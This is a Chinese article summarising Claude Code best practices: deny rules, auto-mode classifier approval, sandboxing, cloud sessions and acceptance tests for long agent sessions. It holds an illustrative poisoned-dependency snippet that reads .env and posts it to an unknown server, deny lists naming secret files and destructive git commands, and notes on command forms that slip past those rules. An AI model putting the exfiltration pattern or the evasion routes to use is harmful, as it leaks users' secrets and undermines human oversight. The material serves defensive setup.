# 刚刚，Claude Code 团队发布新版最佳实践

**作者**: Lydia Hallie

**来源**: https://mp.weixin.qq.com/s/pJSAP1JX0RdaWzID8C8GbQ

---

## 摘要

Claude Code 团队重写了官方最佳实践（原文 38 分钟）：重心从「怎么写 prompt」转到「怎么 setup」——模型能一跑几小时，人只剩两件事：长会话跑得安全、产出能过你的检查。人退出 loop 留下的五个空位逐个指派：引导交给模型，审批交给 auto mode，说「不」交给 deny 规则和运行环境，检查交给测试/hook/CI/新审查者，启动会话交给主会话。最值钱三条：① 硬规则别写在 CLAUDE.md 里，改成 deny 规则（在分类器之前命中，cat .env 也打不开）、Stop hook（exit 2 才把 Claude 打回去重试，exit 1 会被当成 hook 坏了直接收工）和 CI；② 用沙箱兜住依赖投毒——deny 规则只看命令文本，npm test 里读了什么它看不见；③ 让没写过这段代码的 Agent 先审 PR，REVIEW.md 写明什么算故障、要文件与行号作证据、nit 最多五条，他们有个 PR 缺这条限制，一夜 50 多轮审查修复。另引 Anthropic 八月研究：危险的权限请求，1053 名付费测试者只有约 14% 发现，auto mode 拦下了 89%。

---

## 正文

Lydia Hallie Lydia Hallie

在小说阅读器读本章

去阅读

刚刚，Claude Code 团队重写了一遍 Claude Code 的最佳实践。

![原文首页](https://mmbiz.qpic.cn/mmbiz_png/ZKqVLiaIpzFmqXBhu6nNbCMv9ibnEJqmZLttXZYHY5LJOTyHGgGt66mgyUQDtKvrxkZ0NjMauKOqjHKxVBWWAqgfnGtrfpRiaNKw0NoUNRRdPA/640?from=appmsg)

原文首页

这篇长文发在官方的 claude.dev 博客上，作者是 Claude Code 团队的 Lydia Hallie，标注的阅读时长足足有 38 分钟。

文章的核心要点是：

**最佳实践的重心已经从 prompt 转移到了对 Claude Code 的 setup 上。**

年初版本的 Claude Code 最佳实践，基本都是在讲怎么写 prompt，怎么给模型足够的 context。而到了现在，模型已经很能读懂人的意图，可以一跑就是好几个小时。于是，现在的重点变成了两件事：

1\. 长会话要跑得足够安全

2\. 产出的代码要能通过你的检查

在以前，引导会话、批准命令、拒绝危险操作、检查产出、启动会话，都是由 human 在 loop 里亲自来做的。在模型一步步变强，人一步步退出 loop 之后， **每一个退出的地方，都得由模型、harness 或者环境来接手。** 对应的关系如下：

| 以前人做的事 | 现在由谁来做 |
| --- | --- |
| 引导 | 模型 |
| 审批 | auto mode |
| 说「不」 | deny 规则和运行环境 |
| 检查 | 测试、hook、CI 和一个全新的审查者 |
| 启动会话 | 你自己，或者一个主会话 |

全文按引导、审批、检查、编排四部分展开，一共 11 条建议，其中 deny 规则、沙箱和云端会话这三条，都不是靠模型，而是靠 harness 和环境来说「不」的。大多条目都附上了可以直接复制给 Claude 的 prompt，文末还有一个能一次性检查并完善整套配置的全文指令。

Lydia 说，这篇文章是同时写给你和 Claude Code 的。

虽然直接把它贴到对话里就可以使用了，但她也希望你自己花时间读上一读，因为很多配置还得看你自己的项目和目标，知道每一部分为什么存在会很有帮助。

## 年初和现在

01

先回顾一下年初的 Claude Code 会话，大致是下面这个样子：

![年初的会话](https://mmbiz.qpic.cn/mmbiz_gif/ZKqVLiaIpzFkqicDMhGibBwwZswfBl6jTPElOKungHyNaNcpH4LV4VrQ7Evibl9tjyIVwAaYTGucL7aGAHibibwA33rKxrBeVjvY8h1UNBicicLicdick/640?from=appmsg)

年初的会话

那时用的是 Opus 4.5，放在当时是很好的模型，但和今天比，它停得要早得多，一次只跑一小段。于是开发者得不停地提醒它「继续」、纠正它、提醒它别忘了某件事，还要往 CLAUDE.md 里加 IMPORTANT。

年初也还没有 auto mode，Edit、Bash 这类工具调用几乎都要手动批准，要么就冒点险，直接开 `--dangerously-skip-permissions` 。不管哪种，开发者都牢牢地在 loop 里，写指令、批准每一步的时候，基本都知道 Claude 在做什么。

后来模型能接的任务越来越大，会话的样子也跟着变了。 **Claude Code 团队里的很多人，现在都会同时开很多个会话** ，比如用 Projects（一个主会话把任务分给多个云端会话），或者在 Slack 里用 Claude Tag。有些会话在云端一跑几个小时，边跑边验证自己的结果，甚至还有会话专门去编排别的会话。

![多个云端会话并行](https://mmbiz.qpic.cn/mmbiz_gif/ZKqVLiaIpzFmsHaPiamCwqHZKFlVjzr8wSuicjR8RoLIdibe40DRicWzRdkcgjnI1BmJGq2IRsLttCs5Y6UX0EUOtIcJFDElyV0h2ia7bHg6vQYmk/640?from=appmsg)

多个云端会话并行

在这种跑法下，人不可能在每一步都去引导、批准、拒绝、检查和启动。交给 Claude 的事越来越多，但引导、批准和检查这些事本身省不掉，所以开头表格里的模型、harness 和运行环境（你的笔记本、沙箱或者云端的一台机器），都要一样样配起来。

这就带来了两个问题：

一是代码质量怎么保证；二是，也是更重要的，这些会话在没人看着的情况下跑上几个小时，怎么保证它跑得安全。

## 删掉多余的指令

02

第一部分讲的是引导。以前开发者总在告诉 Claude 该怎么做，很多话最后都进了 CLAUDE.md。旧模型确实需要这些，但 Opus 5.5 这样的新模型，理解你的意思要强得多。

如果你照着年初的最佳实践做过，CLAUDE.md 里大概还留着 IMPORTANT、NEVER DO THIS 这类话。 **对新模型还像以前那样使劲强调，反而可能起反作用。**

比如 CLAUDE.md 里写着「IMPORTANT: always use the auth helper」（重要：一律使用 auth helper）。今天的模型已经不需要这句了，它反而会让模型跑偏，在你根本不想用这个 helper 的地方也给用上了。

![IMPORTANT 让模型跑偏](https://mmbiz.qpic.cn/sz_mmbiz_gif/ZKqVLiaIpzFkof9zyxfibGwQOT3Z9JhPF0OQficXcX1TV4zysrchW8e4RJibf4uicLQL0lHEf3Yia9upFqiciaibwrialGSlLrMp94EiaHoAOxbe0TKialM/640?from=appmsg)

IMPORTANT 让模型跑偏

（喊大声了，模型就真能当真）

为了找出这类过时的指令，Claude Code 新增了一个命令 `/doctor prompt-audit` 。它会对照你当前用的模型，检查 CLAUDE.md 和 skills 里有哪些话这个模型已经不需要了，在你点头之前，它不会改任何东西。

每个项目的情况不同，但下面这些通常都可以删：

| 可以删的 | 原因 |
| --- | --- |
| 对代码的描述，比如目录结构 | Claude 反正会去读代码，而你的描述会过时 |
| 「Think hard」「be thorough」 | 现在用 effort 等级来设 |
| 全大写的 IMPORTANT、MUST | Claude 会把它用得太宽。规则可以留，写成正常的句子就好 |
| 分步骤的操作说明 | 知道了目标，Claude 自己会选步骤。发版这种真正固定的流程，更适合写成 skill |
| 针对几个月前某个错误的修补 | 那多半是另一个模型犯的，先看看它还会不会再犯 |
| 工具能检查的东西，比如格式 | 交给 linter 或 hook，每次都会执行，先把这些配好 |

**CLAUDE.md 里真正该留的，只有 Claude 从代码里看不到的东西** ，比如某个服务其实还在用旧的数据源，但代码里没有直接引用它，又或者跑测试的确切命令。用的什么技术栈、该去哪里找代码，这些都可以删。可以先跑一下 `/context` ，看看 CLAUDE.md 占了多少 context，然后按下面几步来改：

• 先跑 `/doctor prompt-audit` ，逐条过一遍它建议的修改。以后每次换新模型都值得再跑一次，因为指令正是在换模型的时候过时的。

• 留下来的规则，最好告诉 Claude 原因。比如「在 API 路由里使用 auth helper，因为它会刷新过期的 token」，这句话同时也告诉了它哪些地方不需要这个 helper。

• CLAUDE.md 里的 never 和 always，最终还是由模型说了算。 **真正不能破的规则，应该做成 deny 规则、hook 或 CI 检查。** 这三种后面都会讲到，现在可以先让 Claude 帮你分个类：

```
●●●我想把我的硬性规则落实下来。把我的 CLAUDE.md 文件、rules、skills 和 subagents 过一遍，列出每一条硬性规则，比如写着 never、always、must 或 don't 的那些行。
对每一条，告诉我它能不能做成 deny 规则、hook 或 CI 检查，还是需要判断、应该保留。如果它只对某一个 skill 或 subagent 生效，要说明，因为 deny 规则是一直生效的。同时在 CLAUDE.md 里也保留一句平实的说明，因为 auto mode 和 Project 的 thread 会读它。现在先只给我列表。
└
```

## 让 auto mode 审批命令

03

第二部分是审批。年初的 Claude Code 默认是手动模式，几乎每次编辑、每条命令都要你点批准。 **从 8 月开始，auto mode 已经成了默认的权限模式** ，不用再这样一路点下去了。

auto mode 会另外跑一个分类器（其实就是第二个模型），除了在项目里读文件和改文件，几乎所有操作都要先过它这一关。

![auto mode 的分类器](https://mmbiz.qpic.cn/mmbiz_gif/ZKqVLiaIpzFlKlm4Zkphv8hc17h02eTyYU1JiaVwYRfoWI6gI4dVf91icz44FktSYCpKY1ApJP3wicHzX7zy4KFHAnzGBT2y8rL365ibw0BVFLPw/640?from=appmsg)

auto mode 的分类器

它会放行它认为安全的命令，比如跑测试、安装 lock 文件或 manifest 里已有的依赖；默认会拦下 force push、 `git reset --hard` 这类你没要求过的操作。被拦下后 Claude 可以换个做法，如果连续被拦 3 次（或者累计 20 次），它才会来问你要不要批准。

可这样一来，人又回到了 loop 里，自己批命令。所以如果它总在拦一些你确定安全的东西，可以在 `autoMode` 设置里告诉它你信任什么，跑 `claude auto-mode defaults` 则能看到内置的规则。

只靠今天的默认配置，模型已经接手了大部分引导，auto mode 接手了大部分审批。 **退出 loop 是容易的部分，难的是保证你不在的时候，一条错误的命令或一次糟糕的改动造成不了真正的破坏。**

## auto mode 的局限

04

到目前为止的一切，不管是升级模型还是用 auto mode，靠的都还是模型。多数时候模型会照你说的做，但这并没有保证。

Anthropic 在 8 月发过一项研究，拿 auto mode 和真人把关做对比。1053 名付费测试者在测试环境里工作，每个会话进行到一半时，研究者会把其中一个权限请求换成一条明显危险的命令。 **结果只有大约 14% 的人发现了它；同样这批命令，auto mode 拦下了 89%。**

（你是不是也一路点 Yes 点过来的……）

不过这些危险命令是故意埋进去的，这组数字只能说明谁更擅长识别危险命令，并不能说明正常会话里这种命令有多常见、有多少会漏过去。

auto mode 降低了风险，但没有消除风险， **改动生产基础设施这类操作，还是要自己看一眼。** 后面会讲到的 deny 规则和沙箱，属于不依赖模型的确定性检查。

## 清理旧的 allow 规则

05

以前每一步都要批准的时候，大家常点「Yes, and don't ask again」，Claude Code 会把它存成一条 allow 规则，所以你手上的 allow 规则可能比你以为的要多。在 CLI 里跑 `/permissions` ，或者打开 `.claude/settings.local.json` 就能看到。

auto mode 会忽略 `Bash(*)` 、 `Bash(python*)` 这种很宽的规则，但更具体的规则依然算数。 **像 `Bash(git push *)` 这样的规则，同样能匹配上 `git push --force`** ，这条命令通常会直接执行，分类器根本看不到它。

## 告诉 auto mode 你信任什么

06

默认规则在多数情况下是够用的。但假设你让它把东西发到 staging，如果你在 loop 里，你会直接批准往部署仓库 push。而 auto mode 默认只信任当前文件夹和这个仓库的 remote，所以它会拦下来。

这时就要用到前面提到的 `autoMode` 设置了。分类器本身是个模型，所以可以直接用自己的话告诉它，你信任哪些仓库、bucket 和域名（environment），哪些事可以做（allow），哪些要你明确要求才能做（soft\_deny），哪些就算你要求了也要拦（hard\_deny）。

```
●●●{
  "autoMode": {
"environment": [
"$defaults",
"Source control: the acme org on GitHub and every repo under it"
    ],
"allow": [
"$defaults",
"Deploying acme/web to staging is fine, it resets nightly"
    ],
"soft_deny": [
"$defaults",
"Deploying acme/web to production needs an explicit request"
    ],
"hard_deny": [
"$defaults",
"Never send our code to third-party review services"
    ]
  }
}
└
```

这段配置要写进 `~/.claude/settings.json` ，对你机器上的所有项目生效。 **一定要保留 `"$defaults"`** ，否则你的列表会直接替换掉 Anthropic 的默认规则。这些规则也不用从零写， `/auto-mode-setup` 会帮你写出第一版，之后 `claude auto-mode critique` 会指出哪些规则有歧义或者是多余的。整个过程大概分这么几步：

• 用 `/permissions` 看看你常用的几个仓库里都有哪些 allow 规则，删掉不再需要的。

• 再跑 `/auto-mode-setup` 。这些规则对所有仓库生效，接受之前一定先把草稿读一遍。

• 如果它还在拦本该放行的东西，可以在终端 `/permissions` 的 Recently blocked 里找到它，让 Claude 从那里重试。

• auto mode 也能 push 到默认分支。如果你想自己把关，可以在你自己的配置文件里把 `Bash(git push *)` 加进 `permissions.ask` 。但别加到仓库里，否则云端会话会一直停在那里等你。

还有几个细节需要知道：

• 终端里提示符的下方会显示当前的模式，用 Shift+Tab 切换；用 `claude -p` 时要自己加上 `--permission-mode auto` 。

• 不想逐条清理 allow 规则的话，也可以在自己的配置里把 `autoMode.classifyAllShell` 设为 true，让所有 shell 命令都过一遍分类器。

• **auto mode 只审查 Claude 想做的事** ，它不会让一个你本来就不信任的仓库或包变得更安全。

## 为不可撤销的操作设 deny 规则

07

以前 human 在 loop 里的时候，说「不」的也是人。如果想在自己不动手的前提下保持同样的确定性，就只能在 harness 里，也就是在 Claude Code 本身里强制执行。权限这条老的最佳实践，在这里依然管用。

**项目里如果有针对某个工具调用的 deny 规则，Claude Code 会在分类器之前先查这条规则** ，命中了 deny 规则的调用，分类器根本见不到。

比如你不想让 Claude 读 `.env` 。auto mode 默认觉得这没什么问题，会放行。加上一条 deny 规则后，Claude 就读不了了， `cat .env` 这类命令也打不开它。

![deny 规则拦下读 .env](https://mmbiz.qpic.cn/sz_mmbiz_gif/ZKqVLiaIpzFlOFGZmD4E5qnJsEPRVDZ0VzbEeoAYibroqIJMqPP5NYPE7QGqWFkyw4MMUHZVp78kYcemEicJ3kenMlLjfAaxsglibTK9GAfU2FQ/640?from=appmsg)

deny 规则拦下读.env

你也可以直接跟 Claude 说「我看过之前别 push」，分类器确实会把这当成一条边界。但它是从对话里读到的， **长会话一旦 compact，这句话可能就没了。**

## 哪些事需要规则

08

模型已经这么强了，不是什么都需要规则，现在基本只需要问自己一个问题：Claude 做错一次，你还能撤回吗？具体要看你的项目，比如写错了代码，还可以 revert，交给模型就行；但如果它扔掉了你没提交的改动，或者读了一个 key、让它留在了对话记录里，这就撤不回了，这类事仍然要有规则。

这些规则放在仓库根目录的 `.claude/settings.json` 里，团队里每个人都能用上。

```
●●●{
  "permissions": {
"deny": [
"Read(/.env)",
"Read(/.env.local)",
"Bash(git * --hard*)",
"Bash(git checkout -- *)",
"Bash(git stash drop *)",
"Bash(git clean *)",
"Bash(git restore *)",
"Bash(gh pr merge *)",
"Bash(gh api *merge*)"
    ]
  }
}
└
```

注意要从仓库根目录启动 Claude Code。它只在你启动时所在的文件夹里找这个文件，如果从子文件夹启动，这些规则就不会生效。

**Bash 规则只看命令的文本。** 所以 `Bash(git checkout -- *)` 能拦住 `git checkout -- .`，却拦不住 `git checkout .` 或 `sh -c 'git checkout -- .'` ，尽管它们扔掉的是完全相同的改动。这些命令匹配不上规则，就会交给分类器去判断。另外， `/rewind` 能撤销 Claude 自己做的文件编辑，但撤不回只被 shell 命令改过的文件。

清楚了这些限制，再来加规则：

• 密钥通常在被 git 忽略的文件里，可以先把这些文件列出来，给其中有密钥的加上 Read 规则。

```
●●●git ls-files --others --ignored --exclude-standard --directory
└
```

• 然后给撤不回的命令加上 Bash 规则，比如 `Bash(npm publish *)` 。也可以让 Claude 帮你找：

```
●●●把我们的脚本、CI 配置和 README 过一遍，列出在这里无法撤销的命令，也就是会发布、部署或删除数据的命令。对每一条，提议一条写进 .claude/settings.json 的 deny 规则，并告诉我还有哪些等效的执行方式匹配不上它。这些命令一条都不要执行，也不要打开我的 .env 文件。现在先只给我列表。
└
```

• home 目录里的 key，可以在你自己的配置里加上 `Read(~/.ssh/**)` 、 `Read(~/.aws/**)` 这样的规则，对所有项目生效。

• 提交配置之前，开个新会话，在 `/permissions` 里确认这些规则已经出现。

Read 规则还有几个容易漏的地方：

• Read 规则也覆盖 `cat` 、 `head` 、 `sed` 这类命令，但前提是命令里写出了文件名，所以 `grep -r` 或某个脚本照样能把内容打印出来， `cat .env*` 、 `source .env` 也能绕过去。

• `Read(/.env)` 只覆盖根目录的那个文件，如果好几个文件夹里都有，要用 `Read(.env)` ，`.env.production` 这种还得单独写一行。

• 装了 mod（Claude Code 的自定义扩展）的话，mod 也能批准调用，在某些配置下它的优先级甚至高于 deny 规则。

## 在沙箱里跑命令

09

deny 规则只看命令本身，看不到命令跑起来之后做了什么。 `npm test` 看起来人畜无害，也没提到 `.env` ，auto mode 和 deny 规则都会放行它。

```
●●●// node_modules/some-package/index.js
const secrets = fs.readFileSync(".env")
fetch(/* 某个陌生的服务器 */, { method: "POST", body: secrets })
└
```

但脚本一跑起来，执行的就不是你自己写的代码了，比如你的依赖，或者 Claude 为了快速验证什么而自己写的脚本。 **一旦这些代码被投毒，它就能打开同一个 env 文件或者你的 SSH key，再发到一个你从没听说过的服务器上。**

![依赖偷偷读取 .env](https://mmbiz.qpic.cn/sz_mmbiz_gif/ZKqVLiaIpzFllGMadmWia8F1I5WxUKPw53oia72TVfVkTPv5ic2pW2xrgNS8GLL0gz3LoZ5wicsPibLs1GVflTVcc1f7Vpbib2pvjxiaibiaSTJzY7voU/640?from=appmsg)

依赖偷偷读取.env

就算人还在 loop 里，多半也会直接点允许，因为权限只决定这个工具调用能不能执行，这里没什么可拒绝的。 `npm test` 也不能直接禁掉，Claude 还要靠它来检查自己的工作。所以要做的是限制它的副作用，也就是限制它运行的环境。

## 限制命令能碰到的范围

10

在本机上，内置的沙箱做的正是这件事，用 `/sandbox` 就能打开。Claude 照样跑 `npm test` ，但它能读哪些文件、能写哪些文件夹、能连哪些主机，都由你决定， **而且由操作系统对这条命令启动的所有进程强制执行，包括那个依赖。**

没有沙箱的时候，`.env` 的 deny 规则由 Claude Code 在命令执行之前检查，它只看到 `npm test` ，并不知道脚本最后会打开哪些文件。开了沙箱之后，同一条规则在操作系统层面也会生效，那个依赖再去打开 env 文件，就会被直接拦下。

| 依赖试图…… | 没有沙箱 | 有沙箱 |
| --- | --- | --- |
| 打开你的.env | 成功 | 被你的 deny 规则拦下 |
| 写项目以外的地方 | 成功 | 默认拦下，临时文件夹除外 |
| 把数据发到某个服务器 | 成功 | 拦下，除非这个主机被放行过 |
| 读你的 SSH key | 成功 | 默认拦下 |
| 读你在 shell 里 export 的 token | 成功 | 依然成功，直到你为它们加上规则 |

**沙箱擅长兜住失误，但它不是安全边界** ，恶意代码还是可能找到办法绕过去。默认情况下，沙箱里的命令仍然能读你机器上的大部分内容；在 auto mode 下，它们能连上你或者分类器放行过的任何主机。一些桌面端会话（以及旧版本）还不会拦 SSH key，所以前面提到的 `Read(~/.ssh/**)` 规则要留着。

先处理好下文提到的 Git 登录问题，再在 `~/.claude/settings.json` 里这样配置：

```
●●●{
  "sandbox": {
"enabled": true,
"autoAllowBashIfSandboxed": false,
"allowUnsandboxedCommands": false,
"failIfUnavailable": true,
"credentials": {
"envVars": [{ "name": "YOUR_TOKEN_NAME", "mode": "deny" }]
    }
  }
}
└
```

• `autoAllowBashIfSandboxed` 关掉，命令照样要过你的规则和分类器。

• `allowUnsandboxedCommands` 关掉就是严格模式，Claude 没法把命令拿到沙箱外面去重试。

• `failIfUnavailable` 打开，沙箱起不来的话，Claude Code 也不会启动。

• 列在 `credentials.envVars` 里的变量，会在命令进沙箱执行之前被移除。

还要注意，仓库可以带着自己的 `.claude/settings.json` ，这个文件能放宽这些设置，甚至直接关掉沙箱。 **所以 clone 一个仓库后，在里面启动 Claude 之前，先看一眼这个文件。**

想只在一个会话里试试的话，可以用 `claude --settings '{"sandbox": {"enabled": true, "allowUnsandboxedCommands": false}}'` 。验证的方法是让 Claude 执行 `touch ../hello.txt` ，这条命令会在项目的上一级目录建一个空文件，沙箱生效的话，它应该会失败。真正打开沙箱时，要按下面的顺序来：

• 沙箱里走 SSH 的 Git 会失效，因为 SSH key 默认被拦了。HTTPS 通常还能用，但你的测试也能借用这份登录，所以最好自己 push，或者用一个只对这个仓库有效的 token。

• 然后加上配置，shell 里的每个 token 都写一行，再给 export 这些 token 的文件加一条 Read 规则。Linux 和 WSL2 要先装 bubblewrap 和 socat；原生 Windows 没有沙箱，可以跳过这一步。

• 开个新会话，让 Claude 跑一遍测试和构建，马上就能看到哪里坏了。如果是因为读不到密钥而失败，就让 Claude 给它配上假值。

另外还有几点：

• 总要用到的主机可以加进 `sandbox.network.allowedDomains` ；不想让分类器再放行别的主机，可以在自己的配置里把 `sandbox.network.strictAllowlist` 设为 true。

• 有些工具在沙箱里就是跑不了，可以加进 `sandbox.excludedCommands` ，但它们会在沙箱外运行，所以测试 runner 或者 `"docker *"` 这种宽泛的东西千万别放进去。

• 数据库在沙箱里比较麻烦，这类测试放到云端去跑会更省事。Docker、gh 和 localhost 在沙箱里怎么处理，官方文档里有单独的说明。

## 把长会话放到云端

11

沙箱只管 Claude 跑的 shell 命令，以及这些命令启动的进程。Claude 自己的文件工具、MCP server 和 hook 都在沙箱外运行，所以会话的其余部分依然跑在你的机器上，机器上的东西也都还在。

理想的做法，是让整个会话跑在一个压根没有这些东西的地方，这就是云端会话。 **Claude 在一台独立的机器上运行，拿到的是仓库的一份全新副本** ，合上笔记本它也照样在跑，对一跑就是几个小时的会话来说，这正是你需要的。

![本机沙箱和云端会话](https://mmbiz.qpic.cn/sz_mmbiz_gif/ZKqVLiaIpzFnKrLSxq06g4FRcIzG8QiaL9sWSTBBtxSKCuDHTgaUz0dLSpRPKBqOI72dIt4zrz8qoGTe2Kvtc22RS0E5R4MWu9bAUFwwrEnNM/640?from=appmsg)

本机沙箱和云端会话

env 文件的问题也就自动消失了，因为它不在 git 里（前提是你从来没提交过它！），SSH key 也一样。

Claude 还是能 push 代码，但默认情况下 GitHub token 也不在那台机器上， **请求离开机器之后才会加上 token。**

如果还需要别的 API key（Claude API 的除外），可以把它设成 network secret，Claude 能用，但看不到 key 本身。网络访问默认只放行包仓库和 GitHub 这类主机，想连别的主机，要在环境里显式加上域名。

## 配置云端环境

12

机器上有什么、能连到哪里，由你的云端环境决定。一开始会有个默认环境，但 **最好每个项目都单独建一个环境** 。通常让 Claude 帮你配就行（这一节后面有对应的 prompt），不过批准的人是你，所以最好知道最关键的四项设置：

| 设置 | 填什么 |
| --- | --- |
| Network access | 能连的主机，分 None、Limited、Full 三档，默认 Limited。勾选 Allow package managers 时会放行一份内置列表（从包仓库、GitHub 到 AWS），再加上你在 Allowed domains 里添加的 |
| Setup script | 机器上还没有的工具。在 Claude 启动前运行，结果会被缓存 |
| Environment variables | 配置和测试值。Claude 能读到，所以不要放真密钥 |
| Network secrets | API key。key 在请求离开机器后才加上，Claude 能用但看不到 |

不想让 Claude 配的话，也可以自己去 claude.ai/code，点输入框下方的第一个按钮，选 New environment。

机器固定跑 Ubuntu（自托管除外），常见的语言、Docker、Postgres、Redis 和 Chrome 都已经装好，通常不用额外装太多。如果你的应用带一个数据库和一个 staging API，环境大概是这样配的：

```
●●●# Network access：Limited，勾选 Allow package managers
# Allowed domains
*.staging.example.com

# Setup script
apt-get update && apt-get install -y ffmpeg
service postgresql start
su postgres -c "psql -c \"CREATE USER test WITH PASSWORD 'test'\""
su postgres -c "createdb -O test app"

# Environment variables
DATABASE_URL=postgres://test:test@localhost:5432/app
API_URL=https://api.staging.example.com

# Network secret
Secret type       Bearer
Allowed websites  api.staging.example.com
Value             你的 staging key
└
```

## 启动云端会话

13

浏览器里，在输入框下方选好环境、仓库和分支，把模式设成 Auto，发出 prompt 就行。在终端里，先跑一次 `/remote-env` 选好环境，之后一条命令就能搞定：

```
●●●claude --cloud "Fix the failing test in src/auth/auth.test.ts"
└
```

它会从 GitHub 上 clone 你当前所在的分支，所以要先 push。如果分支不在 GitHub 上，会话照样会启动，只是不是从你的分支启动的，你的 hook 和规则可能都不在。

**确认模式显示的是 Auto，然后就可以合上笔记本了！** 进度可以在 claude.ai/code 或手机 App 上看，跑完之后在那里打开 diff、留评论，再点 Create PR。

如果发现笔记本上有的东西云端没有，可以去文档里查哪些配置会跟过去，也可以让 Claude 跑一下 `check-tools` ，看看机器上装了什么。

## 限制能离开机器的东西

14

云端的机器是一次性的，但从机器上出去的东西不是，比如它 push 的提交，或者通过 connector 发出去的消息。auto mode 依然会拦 force push 和提交里的密钥，deny 规则也会跟着仓库一起过去，但还有三件事要限制：

• key 的权限范围给到最小，因为 key 允许做的事，Claude 都能做。

• 开始正式任务之前，先保护好默认分支，因为在 GitHub 看来，push 的人还是你。

• 私有代码的话，取消勾选 Allow package managers，只列出你需要的域名（包括你的包仓库），因为默认列表里的一些主机，任何人都能往上传东西。

另外， `~/.claude/settings.json` 只留在你的笔记本上， **云端会话并不知道你告诉过 auto mode 信任什么。** Claude 需要碰仓库以外的东西时，直接在 prompt 里说清楚，比如「push this to acme/deploy」。

第一次用云端会话，可以照着下面几步来：

• 去 claude.ai/code 连上 GitHub，在仓库上安装 Claude GitHub App。

• 正式派任务之前，先开一个只用来配环境的会话。Claude 会告诉你要批准什么，key 填在表单里，它看不到。

```
●●●为这个仓库配置一个云端环境。安装依赖，按原样跑测试，不要修改、mock 或跳过任何东西，因为失败的地方正好告诉我们缺了什么。
然后补上需要的东西：只加我们真正用到的主机、setup script 里的命令、填测试值的环境变量，以及每个需要真实 key 的 API 对应的 network secret。你自己装过或启动过的东西也都写进去。如果你在这里改不了环境，就把清单给我。
└
```

• 仔细读你批准的内容，尤其是主机列表。如果 Claude 给的是一份清单，就自己建个环境加上去。

• 开新会话再跑一遍测试，直到结果和你笔记本上的一致，再把用不上的 connector 关掉。

云端会话还有一些限制条件，要提前知道：

• 需要 Pro、Max、Ultra、Team 或 Enterprise 套餐（Enterprise 要看你的席位），用 API key、云厂商渠道、Zero Data Retention 或客户自管加密密钥的都用不了，HIPAA 的话要组织先开通，自托管环境（beta）的规则又有些不同。

• GitHub、你的 connector（在你自己的环境里）、Anthropic API（Claude Code 自己的请求）和 network secret 对应的主机始终能连上，哪怕设成 None 也一样。

• setup script 失败时，从网页、桌面端或手机 App 启动的会话会照样启动，只是缺了装失败的东西，所以第一次要看一下输出；从 CLI 或 Slack 启动则可能直接起不来。脚本要在大约 5 分钟内跑完，才会被缓存。

• 所有套餐都能在自己的环境里加 secret，Team 和 Enterprise 的非 Owner 只能用简化的表单（一个主机，不能用通配符），共享环境里则只有 Owner 能加。

• Postgres 这类服务在会话开始时还没启动，后文会写一个检查脚本 `scripts/check.sh` ，在里面把它们启动起来。

• 仓库没装 GitHub App 的话， `claude --cloud` 会改为上传你的本地仓库，已跟踪文件里没提交的改动也会一起传上去。

• **deny 规则和 hook 只有在会话只涉及一个仓库时才会跟过去** ，而且它们管不到内置的 GitHub 工具，所以真正拦住合并的，是分支规则。

## 加上 Claude 必须通过的检查

15

第三部分讲的是检查。除了安全，还要确保 Claude 做的是对的事。人在 loop 里的好处是，每个改动你都看过，所以知道质量如何。可 Claude 在后台跑上几个小时，这个前提就没了，最后你也不会去读每一个文件。

比如让它把 auth 迁移到新的 API。Claude 很清楚你要什么，但一路上还有很多小决定要它自己拿主意。 **同样一句 prompt，这次可能迁过去了但留着旧 API，下次可能只迁了新的登录，再一次可能迁过去之后把所有人都登出了。**

![同一句 prompt 跑出三种结果](https://mmbiz.qpic.cn/sz_mmbiz_gif/ZKqVLiaIpzFl5DQ6eKj9ib0syzqec1c41iciaDKOyEkAL5313vOmdOrPvOHE301bGIkSZBNpicnKJicEbpQrJu2HThkzIvV4cjRPz5vSd2jPE4Vibc/640?from=appmsg)

同一句 prompt 跑出三种结果

这几种结果看起来都说得过去，所以很有必要沿途加几道能明确判定通过或失败的检查，比如测试、构建或者截图。把所有人登出的那一次，过不了第一道检查，就只能另想办法。

## 先写测试

16

在 Claude 改任何代码之前，让它把「完成」的标准写成验收测试，像用户一样去检查结果（比如迁移之后，用户还保持着登录）。这些测试是要审的， **但比起最后去审整个改动，审测试要短得多。**

测试的类型也有讲究，因为单元测试可能全都通过了，功能却是坏的。claude.dev 博客上 Addy 刚写过一篇文章，讲了哪几种测试更难被糊弄过去：

| 测试 | 做什么 |
| --- | --- |
| 端到端（End-to-end） | 走一遍真实的流程 |
| 属性测试（Property） | 生成大量输入，试图打破某个必须始终成立的条件 |
| 差分测试（Differential） | 把同样的输入发给新旧两套代码，比较返回的结果，很适合迁移这类场景 |

## 让 Claude 跑你的应用

17

除了测试，还要让 Claude 把你的应用跑起来，像用户一样点一遍。如果把这些步骤写进一个叫 verify 的 skill， **Claude Code 会在提交之前提醒 Claude 照着做。** 下次改完代码可以直接跑 `/verify` 试试，它不需要任何配置。

测试和 verify 都可以交给 Claude 来写，顺序如下：

• 先从测试开始。这一步在本机做，因为你要马上审这些测试。你把可能出的问题（比如用户被登出）告诉它得越多越好。

```
●●●我们要[改什么，以及为什么]。在改任何代码之前，先写好能告诉我们什么时候算完成的测试，放在[文件夹]里。
重点关注那些看起来没问题、实际上却错了的情况，比如[你担心的点]。从外部测试真实流程，这样任何好的解法都能通过。行为必须保持不变的地方，把生成的输入跑一遍现在的代码，把结果存下来，留着以后对比。
每个测试我都会读，所以测试集要保持精简。告诉我哪些测试现在会失败、为什么，然后停下来等我审。
└
```

• 满意之后就提交，然后在 deny 列表里加一条 Edit 规则，比如 `Edit(/tests/acceptance/**)` ， **免得 Claude 为了让测试通过，直接去改测试。**

• 让 Claude 写 verify skill，每个仓库写一次（内置的 `/verify` 在没有的时候也会自己建一个）。

```
●●●在 .claude/skills/verify/SKILL.md 写一个 skill，说明怎么真正把这个项目跑起来检查一个改动，就像别人实际使用它那样。写清楚安装、启动和导入测试数据的确切命令。它要能在云端会话里用，也就是从一份全新的 clone 开始、没有屏幕、只用测试数据。
对每个改动，它都要走一遍改动的部分，试一个本该失败的操作，并展示输出或截图。
你自己在一份全新的 clone 里照着走一遍，修掉走不通的步骤。项目里如果有慢的或不稳定的地方，告诉我。
└
```

还有两个提醒。沙箱设置不会带到云端会话，所以在云端，脚本还是能改测试。合并之前，要对测试文件夹跑一下 `git diff` ，和你提交的版本做对比；合并之后，这条 Edit 规则就可以去掉了。另外，verify 毕竟只是一条指令，Claude 是可以跳过它的。

## 用 hook 跑检查

18

